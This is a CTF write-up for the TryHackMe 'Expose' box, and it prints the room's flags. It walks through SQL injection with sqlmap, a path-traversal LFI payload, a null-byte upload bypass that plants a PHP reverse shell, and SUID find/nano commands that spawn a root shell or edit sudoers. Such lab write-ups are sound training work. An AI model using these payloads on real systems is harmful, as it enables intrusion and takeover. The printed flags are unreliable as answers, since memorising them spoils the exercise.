---
tags:
  - CTF
  - TryHackMe
  - writeup
  - sqli
  - sqlmap
  - lfi
  - file-upload
  - null-byte
  - suid
  - find
  - nano
  - gtfobins
  - php
  - web
  - linux-privesc
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  user: "THM{USER_FLAG_1231_EXPOSE}"
  root: "THM{ROOT_EXPOSED_1001}"
---

# Expose — TryHackMe

---

## Summary

Multi-stage Linux box with a web app on port 1337. Directory enumeration reveals `/admin_101` with a pre-filled email field vulnerable to SQL injection. SQLMap dumps the database, revealing admin credentials and two hidden URL paths in a `config` table. The first hidden path has an LFI vulnerability via a `?file=` parameter (discovered through parameter fuzzing), exposing `/etc/passwd` and user `zeamkish`. The second hidden path is a file upload form (authenticated with the discovered username) with a client-side extension filter bypassed via null byte injection, enabling a PHP reverse shell. SSH credentials found in zeamkish's home directory provide stable access. Root escalation uses SUID `find` or `nano` via GTFOBins.

---

## Flags

| Question | Answer |
|----------|--------|
| User flag | `THM{USER_FLAG_1231_EXPOSE}` |
| Root flag | `THM{ROOT_EXPOSED_1001}` |

---

## Enumeration

```bash
echo "<TARGET_IP> expose.thm" | sudo tee -a /etc/hosts
nmap -sC -sV -p- <TARGET_IP>
```

```
21/tcp   open  ftp     vsftpd 3.0.3 (Anonymous login - empty)
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp   open  http    Apache httpd 2.4.41
1337/tcp open  http    Apache httpd 2.4.41
1883/tcp open  mqtt
```

FTP anonymous login is enabled but the share is empty. Port 80 has a generic page. The main attack surface is port 1337.

### Directory Enumeration

```bash
gobuster dir -u http://<TARGET_IP>:1337 -w /usr/share/seclists/Discovery/Web-Content/big.txt
```

```
/admin       (Status: 301) — static decoy, non-functional
/admin_101   (Status: 301) — real admin login
/phpmyadmin  (Status: 301) — MySQL admin interface
```

---

## Step 1 — SQL Injection on /admin_101

The `/admin_101` login page has a pre-filled email: `hacker@root.thm`. Submitting a login attempt returns a SQL query in the response, confirming injection potential.

Capture the login request in Burp Suite, save to `login.req`:

```bash
sqlmap -r login.req -p email --dump
```

SQLMap confirms the `email` parameter is vulnerable and dumps the `expose` database:

**users table:** Admin credentials (email + password)

**config table:** Two hidden paths with access passwords:
- `/file1010111/index.php` (password stored as hash, crackable)
- `/upload-cv00101011/index.php` (hint: password is machine user starting with "z")

> [!tip] **Config Tables Often Hide Secret Paths**
> SQLMap's `--dump` on the full database reveals more than just user credentials. Configuration tables frequently store hidden endpoints, API keys, and internal settings that aren't visible through normal enumeration.

---

## Step 2 — LFI via Parameter Fuzzing on /file1010111

Login to `/file1010111/index.php` with the cracked hash password. The page hints at parameter fuzzing and hidden DOM elements. Page source reveals a hint to use `file` as the parameter:

```bash
gobuster fuzz -u "http://<TARGET_IP>:1337/file1010111/index.php?FUZZ=/etc/passwd" -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

Or simply:

```
http://<TARGET_IP>:1337/file1010111/index.php?file=../../../../../etc/passwd
```

The LFI dumps `/etc/passwd`, revealing user: **zeamkish**

---

## Step 3 — File Upload Bypass → Reverse Shell

Navigate to `/upload-cv00101011/index.php` and authenticate with username `zeamkish` (the user starting with "z").

The form allows file uploads but has a **client-side JavaScript filter** that only permits `.jpg` and `.png` extensions.

### Bypassing the Filter

**Method: Null byte injection in Burp Suite**

1. Rename a PHP reverse shell to `shell.phpD.jpg`
2. Upload via the form, intercepting in Burp Suite
3. In the hex view, change the `D` character (0x44) to a null byte (0x00)
4. Forward the request

The server processes the filename as `shell.php` (null byte terminates the string), while the JS filter sees `.jpg`.

**Alternative: Double extension**

Rename the shell to `shell.php.jpg` and modify the request in Burp to remove `.jpg`.

### Triggering the Shell

```bash
nc -lnvp 4444
```

Navigate to the upload directory to trigger the shell:

```
http://<TARGET_IP>:1337/upload-cv00101011/upload_thm_1001/shell.php
```

```
www-data@ip:~$ id
uid=33(www-data) gid=33(www-data)
```

---

## Step 4 — SSH Credentials → User Flag

```bash
cat /home/zeamkish/ssh_creds.txt
# zeamkish:<password>
```

SSH in for a stable shell:

```bash
ssh zeamkish@<TARGET_IP>
```

```bash
cat /home/zeamkish/flag.txt
# THM{USER_FLAG_1231_EXPOSE}
```

---

## Step 5 — SUID Privesc → Root Flag

```bash
find / -perm -4000 -type f 2>/dev/null
```

Two SUID binaries owned by root stand out: `/usr/bin/find` and `/usr/bin/nano`.

### Option A: SUID find (GTFOBins)

```bash
/usr/bin/find /root -exec cat "/root/flag.txt" \; 
# THM{ROOT_EXPOSED_1001}
```

Or for a root shell:

```bash
/usr/bin/find . -exec /bin/sh -p \; -quit
```

### Option B: SUID nano (Edit sudoers)

```bash
/usr/bin/nano /etc/sudoers
# Add: zeamkish ALL=(ALL:ALL) ALL
# Save and exit
sudo bash
```

**Root Flag:** `THM{ROOT_EXPOSED_1001}`

---

## Attack Chain Summary

```
Port 1337 → gobuster → /admin_101 (pre-filled email)
  → SQLi on email parameter → SQLMap dumps database
  → Config table reveals hidden paths + passwords
  → /file1010111 → parameter fuzz → ?file= → LFI → /etc/passwd → user zeamkish
  → /upload-cv00101011 → login as zeamkish → file upload
  → Null byte bypass on JS extension filter → PHP reverse shell
  → www-data → ssh_creds.txt → SSH as zeamkish → user flag
  → SUID find/nano → root flag
```

---

## Key Concepts

**SQL Injection with SQLMap**

When a login form returns SQL queries in error responses, it's a strong indicator of injection vulnerability. SQLMap automates the exploitation: save the raw request from Burp Suite to a file, then run `sqlmap -r request.txt -p parameter --dump`. The `-p` flag targets a specific parameter. The `--dump` flag extracts all tables and data, often revealing hidden paths, configuration data, and credentials beyond just the users table.

**Client-Side File Upload Filter Bypass**

JavaScript-based file extension checks (`.jpg`, `.png` only) run in the browser and are trivially bypassed. The null byte technique (`shell.php%00.jpg`) works on older PHP versions where the null byte terminates the filename at the server level. Modern approaches include double extensions, content-type manipulation, or simply disabling JavaScript. Server-side validation with MIME type checking and file content inspection is the proper defense.

**SUID Binaries: find and nano**

Both `find` and `nano` with SUID root are well-documented GTFOBins vectors. `find` executes arbitrary commands via `-exec`. `nano` can read/write any file on the system, including `/etc/shadow` (for hash cracking) or `/etc/sudoers` (for granting sudo). The key principle: any SUID binary that can read files, write files, or execute commands provides a path to root.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| FTP anonymous access | Share is empty, no files |
| /admin login page | Static decoy, non-functional |
| /phpmyadmin with root | No valid credentials, locked down |
| MQTT service (port 1883) | No useful data or exploitation path |
| PwnKit (CVE-2021-4034) | Not exploitable on this machine |

---

## Lessons Learned

1. **Decoy admin pages are common in CTFs.** When `/admin` is a dead end, enumerate further. `/admin_101`, `/admin_panel`, `/administrator` are all worth checking. The pre-filled email field on `/admin_101` was the real entry point.

2. **SQLMap's `--dump` reveals more than credentials.** Always dump the full database, not just the users table. Config/settings tables frequently contain hidden paths, API keys, and internal secrets that unlock the next phase of the attack.

3. **Client-side validation is not validation.** JavaScript file extension checks can be bypassed by intercepting the request in Burp Suite and modifying the filename. Always implement server-side validation with allowlists, MIME type checking, and file content inspection.

4. **Parameter fuzzing unlocks hidden functionality.** When a page hints at parameter-based access but you don't know the parameter name, use gobuster fuzz, ffuf, or wfuzz to discover it. Common parameter names include `file`, `page`, `id`, `path`, `include`.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory enumeration + parameter fuzzing |
| Burp Suite | Request interception, SQLi testing, upload bypass |
| `sqlmap` | SQL injection exploitation and database dumping |
| CrackStation | Hash cracking (config table password) |
| PHP reverse shell | Initial foothold via file upload |
| `nc` | Reverse shell listener |
| GTFOBins | SUID find/nano exploitation reference |

---

*TryHackMe — Expose | Pwned*
